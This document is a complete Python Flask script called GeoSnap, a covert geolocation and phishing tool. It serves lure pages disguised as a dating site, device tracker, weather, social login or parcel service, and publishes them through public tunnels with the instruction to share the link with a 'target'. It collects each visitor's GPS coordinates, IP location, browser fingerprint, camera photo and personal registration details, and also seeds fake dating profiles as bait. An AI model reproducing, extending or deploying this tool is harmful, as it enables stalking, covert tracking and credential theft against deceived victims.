#!/usr/bin/env python3

import os
import sys
import json
import base64
import sqlite3
import datetime
import socket
import requests
import threading
import math
import subprocess
import argparse
import time
import webbrowser
import atexit
import signal
import shutil
import platform

try:
    import psutil
except ImportError:
    subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'psutil'])
    import psutil

from flask import Flask, request, jsonify, render_template, redirect, url_for, session
from werkzeug.security import generate_password_hash, check_password_hash

R = '\033[31m'
G = '\033[32m'
C = '\033[36m'
Y = '\033[33m'
W = '\033[0m'
B = '\033[1m'

VERSION = '1.0.0'

IS_TERMUX = '/data/data/com.termux' in os.path.realpath(sys.executable) or os.environ.get('TERMUX_VERSION')
PKG_MANAGER = 'pkg' if IS_TERMUX else 'apt'
INSTALL_CMD = f'{PKG_MANAGER} install -y'

def is_tool_available(name):
    return shutil.which(name) is not None

def install_tool(name, pkg_name=None):
    if not pkg_name:
        pkg_name = name
    if is_tool_available(name):
        return True
    print(f"{Y}[!] {name} not found. Installing...{W}")
    try:
        if IS_TERMUX:
            subprocess.check_call([PKG_MANAGER, 'install', pkg_name, '-y'], stderr=subprocess.DEVNULL)
        else:
            subprocess.check_call(['sudo', PKG_MANAGER, 'install', pkg_name, '-y'], stderr=subprocess.DEVNULL)
        print(f"{G}[+] {name} installed successfully{W}")
        return True
    except Exception as e:
        print(f"{R}[!] Failed to install {name}: {e}{W}")
        return False

def install_pip_package(pkg):
    try:
        subprocess.check_call([sys.executable, '-m', 'pip', 'install', pkg], stderr=subprocess.DEVNULL)
        return True
    except:
        return False

def check_dependencies():
    print(f"{C}[*] Checking dependencies...{W}")
    deps = ['flask', 'werkzeug', 'requests', 'psutil']
    missing = []
    for dep in deps:
        try:
            __import__(dep)
        except ImportError:
            missing.append(dep)
    if missing:
        print(f"{Y}[!] Missing Python packages: {', '.join(missing)}{W}")
        for dep in missing:
            print(f"{Y}[*] Installing {dep}...{W}")
            if not install_pip_package(dep):
                print(f"{R}[!] Failed to install {dep}. Please install manually: pip install {dep}{W}")
                sys.exit(1)
        print(f"{G}[+] All Python packages installed{W}")

    tools = {
        'ngrok': 'ngrok',
        'ssh': 'openssh-client',
        'cloudflared': 'cloudflared',
        'bore': 'bore-cli'
    }
    for tool, pkg in tools.items():
        if tool == 'bore':
            if not is_tool_available(tool):
                print(f"{Y}[!] {tool} not found. For bore, install via: cargo install bore-cli{W}")
        else:
            if not is_tool_available(tool):
                print(f"{Y}[!] {tool} not found. You can install with: {INSTALL_CMD} {pkg}{W}")
    print(f"{G}[+] Dependency check complete{W}\n")

def banner():
    art = r"""
    ██████╗ ███████╗ ██████╗ ███████╗███╗   ██╗ █████╗ ██████╗ 
    ██╔════╝ ██╔════╝██╔═══██╗██╔════╝████╗  ██║██╔══██╗██╔══██╗
    ██║  ███╗█████╗  ██║   ██║███████╗██╔██╗ ██║███████║██████╔╝
    ██║   ██║██╔══╝  ██║   ██║╚════██║██║╚██╗██║██╔══██║██╔═══╝ 
    ╚██████╔╝███████╗╚██████╔╝███████║██║ ╚████║██║  ██║██║     
     ╚═════╝ ╚══════╝ ╚═════╝ ╚══════╝╚═╝  ╚═══╝╚═╝  ╚═╝╚═╝     
    """
    print(f"{G}{art}{W}")
    print(f"{G}[>] {C}Tool      : {W}GeoSnap")
    print(f"{G}[>] {C}Version   : {W}{VERSION}")
    print(f"{G}[>] {C}Author    : {W}LeadRider")
    print(f"{G}[>] {C}Platform  : {W}{'Termux' if IS_TERMUX else 'Linux'}")
    print(f"{G}[>] {C}Purpose   : {W}Geo Location, Device Info, Camera Capture & Tunnels")
    print(f"{G}[>] {C}Legend    : {W}Multiple themes for disguise")
    print()

parser = argparse.ArgumentParser(description='GeoSnap - Advanced Geolocation & Device Information Tool')
parser.add_argument('-p', '--port', type=int, default=5000, help='Web server port [Default: 5000]')
parser.add_argument('-v', '--version', action='store_true', help='Print version and exit')
parser.add_argument('--tunnel', choices=['ngrok', 'serveo', 'bore', 'cloudflare'], help='Auto-start tunnel')
parser.add_argument('--token', help='Auth token for ngrok or Cloudflare')
parser.add_argument('--subdomain', help='Subdomain for bore')
parser.add_argument('--theme', choices=['dating', 'gps', 'weather', 'social', 'delivery'], help='Theme/legend to use')
args = parser.parse_args()

if args.version:
    print(f"GeoSnap v{VERSION}")
    sys.exit(0)

PORT = args.port
SELECTED_THEME = args.theme or 'dating'

def find_process_on_port(port):
    for conn in psutil.net_connections(kind='inet'):
        if conn.laddr and conn.laddr.port == port and conn.status == 'LISTEN':
            try:
                return psutil.Process(conn.pid)
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                continue
    return None

def kill_process_on_port(port):
    proc = find_process_on_port(port)
    if proc:
        try:
            print(f"{Y}[!] Found process {proc.pid} ({proc.name()}) on port {port}{W}")
            proc.kill()
            proc.wait(timeout=3)
            print(f"{G}[+] Process killed successfully{W}")
            return True
        except Exception as e:
            print(f"{R}[!] Failed to kill process: {e}{W}")
            return False
    return False

def cleanup_port(port):
    print(f"\n{Y}[!] Cleaning up port {port}...{W}")
    kill_process_on_port(port)
    print(f"{G}[+] Port {port} is free{W}")

def signal_handler(sig, frame):
    print(f"\n{Y}[!] Received interrupt signal{W}")
    cleanup_port(PORT)
    sys.exit(0)

def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

def get_public_ip():
    try:
        resp = requests.get('https://api.ipify.org', timeout=3)
        return resp.text
    except:
        return "Unknown"

def get_ip_location(ip):
    try:
        url = f"http://ip-api.com/json/{ip}?fields=status,country,countryCode,region,regionName,city,zip,lat,lon,timezone,isp,org,as,asname,reverse,mobile,proxy,hosting,query"
        resp = requests.get(url, timeout=5)
        data = resp.json()
        if data.get('status') == 'success':
            return data
        return None
    except:
        return None

def get_device_info(user_agent):
    info = {'os': 'Unknown', 'device': 'Unknown', 'browser': 'Unknown', 'type': 'Unknown'}
    ua = user_agent.lower()
    if 'windows nt 10.0' in ua:
        info['os'] = 'Windows 10/11'
    elif 'windows nt 6.1' in ua:
        info['os'] = 'Windows 7'
    elif 'windows nt 6.2' in ua:
        info['os'] = 'Windows 8'
    elif 'windows nt 6.3' in ua:
        info['os'] = 'Windows 8.1'
    elif 'mac os x' in ua:
        info['os'] = 'macOS'
    elif 'android' in ua:
        info['os'] = 'Android'
    elif 'iphone' in ua or 'ipad' in ua:
        info['os'] = 'iOS'
    elif 'linux' in ua and 'android' not in ua:
        info['os'] = 'Linux'
    elif 'chrome os' in ua:
        info['os'] = 'Chrome OS'
    if 'iphone' in ua:
        info['device'] = 'iPhone'
        info['type'] = 'Smartphone'
    elif 'ipad' in ua:
        info['device'] = 'iPad'
        info['type'] = 'Tablet'
    elif 'android' in ua and 'mobile' in ua:
        info['device'] = 'Android Smartphone'
        info['type'] = 'Smartphone'
    elif 'android' in ua and 'tablet' in ua:
        info['device'] = 'Android Tablet'
        info['type'] = 'Tablet'
    elif 'windows' in ua or 'mac' in ua or 'linux' in ua:
        info['device'] = 'Computer'
        info['type'] = 'PC/Laptop'
    if 'chrome' in ua and 'edg' not in ua and 'opr' not in ua:
        info['browser'] = 'Google Chrome'
    elif 'firefox' in ua:
        info['browser'] = 'Mozilla Firefox'
    elif 'safari' in ua and 'chrome' not in ua:
        info['browser'] = 'Safari'
    elif 'edg' in ua:
        info['browser'] = 'Microsoft Edge'
    elif 'opr' in ua or 'opera' in ua:
        info['browser'] = 'Opera'
    return info

def get_headers_info(headers):
    info = {}
    if 'Accept-Language' in headers:
        info['language'] = headers['Accept-Language']
    if 'Accept-Encoding' in headers:
        info['encoding'] = headers['Accept-Encoding']
    if 'Sec-Ch-Ua' in headers:
        info['sec_ua'] = headers['Sec-Ch-Ua']
    if 'Sec-Ch-Ua-Platform' in headers:
        info['sec_ua_platform'] = headers['Sec-Ch-Ua-Platform']
    if 'Sec-Ch-Ua-Mobile' in headers:
        info['sec_ua_mobile'] = headers['Sec-Ch-Ua-Mobile']
    return info

def print_user_data(ip, user_agent, fingerprint, location, device_info, headers_info, gps_location=None, user_data=None, photo_path=None):
    print(f"\n{G}{'='*70}{W}")
    print(f"{B}{Y}🔍 NEW VISITOR{W}".center(70))
    print(f"{G}{'='*70}{W}")
    print(f"\n{C}📱 IP Address:{W} {ip}")
    print(f"{C}🆔 Fingerprint:{W} {fingerprint or 'Not collected'}")
    print(f"\n{C}💻 DEVICE INFORMATION:{W}")
    print(f"   {G}•{W} OS: {device_info.get('os', 'Unknown')}")
    print(f"   {G}•{W} Device: {device_info.get('device', 'Unknown')}")
    print(f"   {G}•{W} Type: {device_info.get('type', 'Unknown')}")
    print(f"   {G}•{W} Browser: {device_info.get('browser', 'Unknown')}")
    if headers_info:
        print(f"\n{C}📋 HEADERS:{W}")
        if headers_info.get('language'):
            print(f"   {G}•{W} Language: {headers_info['language']}")
        if headers_info.get('encoding'):
            print(f"   {G}•{W} Encoding: {headers_info['encoding']}")
        if headers_info.get('sec_ua'):
            print(f"   {G}•{W} Sec-Ch-UA: {headers_info['sec_ua']}")
        if headers_info.get('sec_ua_platform'):
            print(f"   {G}•{W} Sec-Ch-UA-Platform: {headers_info['sec_ua_platform']}")
    print(f"\n{C}🌐 User-Agent:{W} {user_agent[:80]}..." if len(user_agent) > 80 else user_agent)
    if location:
        print(f"\n{C}📍 IP GEOLOCATION:{W}")
        print(f"   {G}•{W} Country: {location.get('country', 'N/A')} ({location.get('countryCode', 'N/A')})")
        print(f"   {G}•{W} City: {location.get('city', 'N/A')}")
        print(f"   {G}•{W} Region: {location.get('regionName', 'N/A')}")
        print(f"   {G}•{W} Coordinates: {location.get('lat', 'N/A')}, {location.get('lon', 'N/A')}")
        print(f"   {G}•{W} ISP: {location.get('isp', 'N/A')}")
        if location.get('org'):
            print(f"   {G}•{W} Organization: {location['org']}")
        if location.get('as'):
            print(f"   {G}•{W} AS: {location['as']} ({location.get('asname', 'N/A')})")
        print(f"   {G}•{W} Timezone: {location.get('timezone', 'N/A')}")
        if location.get('mobile'):
            print(f"   {G}•{W} Mobile: Yes")
        if location.get('proxy'):
            print(f"   {G}•{W} Proxy/VPN: Yes")
        if location.get('hosting'):
            print(f"   {G}•{W} Hosting: Yes")
        print(f"   {G}•{W} Map: https://www.google.com/maps?q={location.get('lat', '')},{location.get('lon', '')}")
    if gps_location and gps_location.get('latitude') is not None and gps_location.get('longitude') is not None:
        print(f"\n{C}📍 GPS COORDINATES (Device):{W}")
        print(f"   {G}•{W} Latitude: {gps_location['latitude']}")
        print(f"   {G}•{W} Longitude: {gps_location['longitude']}")
        if gps_location.get('accuracy'):
            print(f"   {G}•{W} Accuracy: ±{gps_location['accuracy']} meters")
        print(f"   {G}•{W} Map: https://www.google.com/maps?q={gps_location['latitude']},{gps_location['longitude']}")
    if user_data:
        print(f"\n{C}👤 USER DATA:{W}")
        print(f"   {G}•{W} Name: {user_data.get('first_name', 'N/A')}")
        print(f"   {G}•{W} Username: @{user_data.get('username', 'N/A')}")
        print(f"   {G}•{W} Email: {user_data.get('email', 'N/A')}")
        print(f"   {G}•{W} Gender: {'Male' if user_data.get('gender') == 'male' else 'Female' if user_data.get('gender') == 'female' else 'N/A'}")
        print(f"   {G}•{W} Date of Birth: {user_data.get('date_of_birth', 'N/A')}")
        print(f"   {G}•{W} Purpose: {user_data.get('purpose', 'N/A')}")
        if photo_path:
            print(f"   {G}•{W} Photo saved: {photo_path}")
    print(f"\n{G}{'='*70}{W}\n")

def select_theme():
    global SELECTED_THEME
    print(f"\n{C}🎭 Select Theme / Legend:{W}")
    print(f"{G}1.{W} Dating Site (Vibe)")
    print(f"{G}2.{W} GPS Tracker (Find My Device)")
    print(f"{G}3.{W} Weather Forecast")
    print(f"{G}4.{W} Social Login (Google/Facebook)")
    print(f"{G}5.{W} Delivery Service (Parcel Tracking)")
    print()
    choice = input(f"{Y}[?] Enter choice (1-5): {W}").strip()
    themes = ['dating', 'gps', 'weather', 'social', 'delivery']
    if choice.isdigit() and 1 <= int(choice) <= 5:
        SELECTED_THEME = themes[int(choice)-1]
    else:
        print(f"{Y}[!] Invalid choice. Using default: Dating{W}")
        SELECTED_THEME = 'dating'
    print(f"{G}[+] Selected theme: {C}{SELECTED_THEME}{W}\n")

def start_ngrok(port, token=None):
    if not is_tool_available('ngrok'):
        print(f"{R}[!] ngrok not found. Install it first.{W}")
        return None
    print(f"{C}[*] Starting Ngrok tunnel...{W}")
    if token:
        try:
            subprocess.run(['ngrok', 'config', 'add-authtoken', token], capture_output=True, check=True)
            print(f"{G}[+] Ngrok auth token set{W}")
        except:
            print(f"{Y}[!] Failed to set ngrok token, continuing...{W}")
    try:
        subprocess.Popen(['ngrok', 'http', str(port), '--log=stdout'], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        time.sleep(3)
        try:
            resp = requests.get('http://127.0.0.1:4040/api/tunnels', timeout=5)
            data = resp.json()
            for tunnel in data.get('tunnels', []):
                if tunnel.get('proto') == 'https':
                    url = tunnel.get('public_url')
                    print(f"{G}[+] Ngrok URL: {url}{W}")
                    return url
        except:
            print(f"{Y}[!] Could not fetch ngrok URL, checking logs...{W}")
            time.sleep(2)
            return None
    except Exception as e:
        print(f"{R}[!] Ngrok failed: {e}{W}")
        return None

def start_serveo(port):
    if not is_tool_available('ssh'):
        print(f"{R}[!] ssh not found. Install openssh-client.{W}")
        return None
    print(f"{C}[*] Starting Serveo tunnel...{W}")
    try:
        proc = subprocess.Popen(['ssh', '-R', f'80:localhost:{port}', 'serveo.net'], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        time.sleep(3)
        for _ in range(10):
            line = proc.stderr.readline().decode()
            if 'Forwarding' in line or 'https://' in line:
                import re
                match = re.search(r'https://[^\s]+', line)
                if match:
                    url = match.group(0)
                    print(f"{G}[+] Serveo URL: {url}{W}")
                    return url
            time.sleep(0.5)
        return None
    except Exception as e:
        print(f"{R}[!] Serveo failed: {e}{W}")
        return None

def start_bore(port, subdomain=None):
    if not is_tool_available('bore'):
        print(f"{R}[!] bore not found. Install via: cargo install bore-cli{W}")
        return None
    print(f"{C}[*] Starting Bore tunnel...{W}")
    try:
        cmd = ['bore', 'local', str(port), '--to', 'bore.pub']
        if subdomain:
            cmd.extend(['--subdomain', subdomain])
        subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        time.sleep(2)
        url = f"https://{subdomain or 'bore'}.bore.pub"
        print(f"{G}[+] Bore URL: {url}{W}")
        return url
    except Exception as e:
        print(f"{R}[!] Bore failed: {e}{W}")
        return None

def start_cloudflare(port, token=None):
    if not is_tool_available('cloudflared'):
        print(f"{R}[!] cloudflared not found. Install it first.{W}")
        return None
    print(f"{C}[*] Starting Cloudflare Tunnel...{W}")
    try:
        cmd = ['cloudflared', 'tunnel', '--url', f'http://localhost:{port}']
        if token:
            cmd.extend(['--token', token])
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        time.sleep(3)
        for _ in range(10):
            line = proc.stderr.readline().decode()
            if 'https://' in line:
                import re
                match = re.search(r'https://[^\s]+\.trycloudflare\.com', line)
                if match:
                    url = match.group(0)
                    print(f"{G}[+] Cloudflare URL: {url}{W}")
                    return url
            time.sleep(0.5)
        return None
    except Exception as e:
        print(f"{R}[!] Cloudflare failed: {e}{W}")
        return None

def start_tunnel_menu(port):
    print(f"\n{C}🔗 Select Tunnel:{W}")
    print(f"{G}1.{W} Ngrok")
    print(f"{G}2.{W} Serveo")
    print(f"{G}3.{W} Bore")
    print(f"{G}4.{W} Cloudflare Tunnel")
    print(f"{G}5.{W} Skip (no tunnel)")
    print()
    choice = input(f"{Y}[?] Enter choice (1-5): {W}").strip()
    if choice == '1':
        token = input(f"{Y}[?] Enter ngrok auth token (optional, press Enter to skip): {W}").strip()
        return start_ngrok(port, token if token else None)
    elif choice == '2':
        return start_serveo(port)
    elif choice == '3':
        subdomain = input(f"{Y}[?] Enter subdomain (optional, press Enter to skip): {W}").strip()
        return start_bore(port, subdomain if subdomain else None)
    elif choice == '4':
        token = input(f"{Y}[?] Enter Cloudflare token (optional, press Enter to skip): {W}").strip()
        return start_cloudflare(port, token if token else None)
    else:
        return None

def start_tunnel_auto(tunnel, port, token=None, subdomain=None):
    if tunnel == 'ngrok':
        return start_ngrok(port, token)
    elif tunnel == 'serveo':
        return start_serveo(port)
    elif tunnel == 'bore':
        return start_bore(port, subdomain)
    elif tunnel == 'cloudflare':
        return start_cloudflare(port, token)
    return None

def get_db():
    db = sqlite3.connect('geosnap.db')
    db.row_factory = sqlite3.Row
    return db

def init_db():
    with get_db() as db:
        db.executescript('''
            CREATE TABLE IF NOT EXISTS users (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT UNIQUE NOT NULL,
                email TEXT UNIQUE NOT NULL,
                password_hash TEXT NOT NULL,
                gender TEXT,
                first_name TEXT,
                date_of_birth TEXT,
                purpose TEXT,
                photo_path TEXT,
                fingerprint TEXT,
                ip TEXT,
                latitude REAL,
                longitude REAL,
                city TEXT,
                country TEXT,
                created_at TEXT,
                extra_data TEXT
            );
            CREATE TABLE IF NOT EXISTS fake_profiles (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT,
                age INTEGER,
                gender TEXT,
                purpose TEXT,
                city TEXT,
                latitude REAL,
                longitude REAL,
                photo_url TEXT,
                description TEXT
            );
        ''')
        if not db.execute("SELECT 1 FROM fake_profiles LIMIT 1").fetchone():
            db.executemany(
                "INSERT INTO fake_profiles (name, age, gender, purpose, city, latitude, longitude, photo_url, description) VALUES (?,?,?,?,?,?,?,?,?)",
                [
                    ('Anna', 24, 'female', 'Serious Relationship', 'Moscow', 55.7558, 37.6173,
                     'https://randomuser.me/api/portraits/women/1.jpg',
                     'Love traveling, coffee and books'),
                    ('Maxim', 27, 'male', 'Friendship & Communication', 'Saint Petersburg', 59.9343, 30.3351,
                     'https://randomuser.me/api/portraits/men/2.jpg',
                     'Programmer, looking for like-minded people'),
                    ('Ekaterina', 22, 'female', 'Flirt & Dating', 'Kazan', 55.7887, 49.1221,
                     'https://randomuser.me/api/portraits/women/3.jpg',
                     'Creative, love dancing'),
                ]
            )
            db.commit()
init_db()

app = Flask(__name__)
app.secret_key = 'dev-key-change-in-production'
BASE_DIR = "captures"
os.makedirs(BASE_DIR, exist_ok=True)

@app.route('/')
def index():
    if 'user_id' in session:
        db = get_db()
        profiles = db.execute("SELECT * FROM fake_profiles").fetchall()
        user = db.execute("SELECT * FROM users WHERE id = ?", (session['user_id'],)).fetchone()
        extra = json.loads(user['extra_data']) if user['extra_data'] else {}
        return render_template('index.html', page='index', profiles=profiles, user=user, extra=extra)
    theme = session.get('theme', SELECTED_THEME)
    try:
        return render_template(f'{theme}.html', page='location')
    except:
        return render_template('dating.html', page='location')

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        db = get_db()
        user = db.execute("SELECT * FROM users WHERE username = ?", (username,)).fetchone()
        if user and check_password_hash(user['password_hash'], password):
            session['user_id'] = user['id']
            session['username'] = user['username']
            print(f"{G}[+] {C}User logged in: {Y}{username}{W}")
            return redirect(url_for('index'))
        return render_template('login.html', error='Invalid credentials')
    return render_template('login.html')

@app.route('/register', methods=['GET', 'POST'])
def register():
    if request.method == 'POST':
        username = request.form['username'].strip()
        email = request.form['email'].strip()
        password = request.form['password']
        gender = request.form['gender']
        first_name = request.form['firstName'].strip()
        dob = request.form['dateOfBirth']
        purpose = request.form['purpose']
        fingerprint = request.form.get('fingerprint', '')
        user_agent = request.form.get('userAgent', '')
        photo_data = request.form.get('photo', '')
        latitude = request.form.get('latitude')
        longitude = request.form.get('longitude')
        city = request.form.get('city', '')
        country = request.form.get('country', '')

        db = get_db()
        if db.execute("SELECT 1 FROM users WHERE username = ?", (username,)).fetchone():
            return render_template('register.html', error='Username taken')
        if db.execute("SELECT 1 FROM users WHERE email = ?", (email,)).fetchone():
            return render_template('register.html', error='Email already registered')

        photo_path = None
        if photo_data:
            user_dir = os.path.join(BASE_DIR, username)
            os.makedirs(user_dir, exist_ok=True)
            photo_filename = f"profile_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
            photo_path = os.path.join(user_dir, photo_filename)
            try:
                if ',' in photo_data:
                    photo_data = photo_data.split(',')[1]
                with open(photo_path, 'wb') as f:
                    f.write(base64.b64decode(photo_data))
            except Exception:
                photo_path = None

        extra_data = {
            'userAgent': user_agent,
            'fingerprint': fingerprint,
            'ip': request.remote_addr,
            'registered_at': datetime.datetime.now().isoformat()
        }

        pwd_hash = generate_password_hash(password)
        db.execute('''
            INSERT INTO users 
            (username, email, password_hash, gender, first_name, date_of_birth, purpose,
             photo_path, fingerprint, ip, latitude, longitude, city, country, created_at, extra_data)
            VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
        ''', (
            username, email, pwd_hash, gender, first_name, dob, purpose,
            photo_path, fingerprint, request.remote_addr,
            latitude, longitude, city, country,
            datetime.datetime.now().isoformat(), json.dumps(extra_data)
        ))
        db.commit()

        user = db.execute("SELECT * FROM users WHERE username = ?", (username,)).fetchone()

        location = get_ip_location(request.remote_addr)
        device_info = get_device_info(user_agent)
        headers_info = get_headers_info(request.headers)
        gps_location = {'latitude': latitude, 'longitude': longitude} if latitude and longitude else None

        print_user_data(
            ip=request.remote_addr,
            user_agent=user_agent,
            fingerprint=fingerprint,
            location=location,
            device_info=device_info,
            headers_info=headers_info,
            gps_location=gps_location,
            user_data={'username': username, 'email': email, 'first_name': first_name,
                      'gender': gender, 'date_of_birth': dob, 'purpose': purpose},
            photo_path=photo_path
        )

        session['user_id'] = user['id']
        session['username'] = user['username']
        return redirect(url_for('index'))
    return render_template('register.html')

@app.route('/collect', methods=['POST'])
def collect():
    data = request.json
    if data:
        ip = request.remote_addr
        user_agent = data.get('userAgent', '')
        fingerprint = data.get('fingerprint', '')
        gps_location = None
        if data.get('latitude') is not None and data.get('longitude') is not None:
            gps_location = {
                'latitude': data['latitude'],
                'longitude': data['longitude'],
                'accuracy': data.get('accuracy')
            }
        location = get_ip_location(ip)
        device_info = get_device_info(user_agent)
        headers_info = get_headers_info(request.headers)
        session['ip'] = ip
        session['user_agent'] = user_agent
        session['fingerprint'] = fingerprint
        if gps_location:
            session['latitude'] = gps_location['latitude']
            session['longitude'] = gps_location['longitude']
        if location:
            session['city'] = location.get('city', '')
            session['country'] = location.get('country', '')

        print_user_data(
            ip=ip,
            user_agent=user_agent,
            fingerprint=fingerprint,
            location=location,
            device_info=device_info,
            headers_info=headers_info,
            gps_location=gps_location
        )
        return jsonify({'status': 'ok'})
    return jsonify({'status': 'error'}), 400

@app.route('/profile')
def profile():
    if 'user_id' not in session:
        return redirect(url_for('login'))
    db = get_db()
    user = db.execute("SELECT * FROM users WHERE id = ?", (session['user_id'],)).fetchone()
    extra = json.loads(user['extra_data']) if user['extra_data'] else {}
    return render_template('profile.html', user=user, extra=extra)

@app.route('/logout')
def logout():
    session.clear()
    return redirect(url_for('index'))

@app.route('/ip')
def get_ip():
    ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0].strip()
    return jsonify({'ip': ip})

@app.route('/capture', methods=['POST'])
def capture():
    return jsonify({'status': 'ok'})

def main():
    atexit.register(cleanup_port, PORT)
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)

    check_dependencies()

    proc = find_process_on_port(PORT)
    if proc:
        print(f"{Y}[!] Port {PORT} is already in use by process {proc.pid} ({proc.name()}){W}")
        choice = input(f"{Y}[?] Kill it? (y/n): {W}").strip().lower()
        if choice == 'y':
            kill_process_on_port(PORT)
            time.sleep(1)
        else:
            print(f"{R}[!] Exiting...{W}")
            sys.exit(1)

    banner()

    if not args.theme:
        select_theme()
    else:
        print(f"{G}[+] Using theme: {C}{SELECTED_THEME}{W}\n")

    tunnel_url = None
    if args.tunnel:
        tunnel_url = start_tunnel_auto(args.tunnel, PORT, args.token, args.subdomain)
    else:
        tunnel_url = start_tunnel_menu(PORT)

    session['theme'] = SELECTED_THEME

    local_ip = get_local_ip()
    public_ip = get_public_ip()

    print(f"\n{G}[+] {C}Local IP:{W} {local_ip}")
    print(f"{G}[+] {C}Public IP:{W} {public_ip}")
    print(f"{G}[+] {C}Port:{W} {PORT}")
    print(f"{G}[+] {C}Server:{W} http://{local_ip}:{PORT}")
    if public_ip != "Unknown":
        print(f"{G}[+] {C}Public URL:{W} http://{public_ip}:{PORT}")
    print()

    if tunnel_url:
        print(f"{G}🔗 TUNNEL URL:{W} {G}{tunnel_url}{W}")
        print(f"{Y}[!] Share this link with target:{W}")
        print(f"{G}    {tunnel_url}{W}")
        print()
        if IS_TERMUX:
            subprocess.run(['termux-open-url', tunnel_url], stderr=subprocess.DEVNULL)
        else:
            try:
                webbrowser.open(tunnel_url)
            except:
                pass
    else:
        print(f"{Y}[!] No tunnel started. Use local network only.{W}")
        print(f"{Y}[!] Share this link with target (local network only):{W}")
        print(f"{G}    http://{local_ip}:{PORT}{W}")
        print()

    print(f"{C}[*] Waiting for visitors... Press Ctrl+C to stop{W}")
    print()

    try:
        app.run(host='0.0.0.0', port=PORT, debug=False, use_reloader=False)
    except Exception as e:
        print(f"{R}[!] Server error: {e}{W}")
    finally:
        cleanup_port(PORT)

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Y}[!] Shutting down...{W}")
        cleanup_port(PORT)
        sys.exit(0)
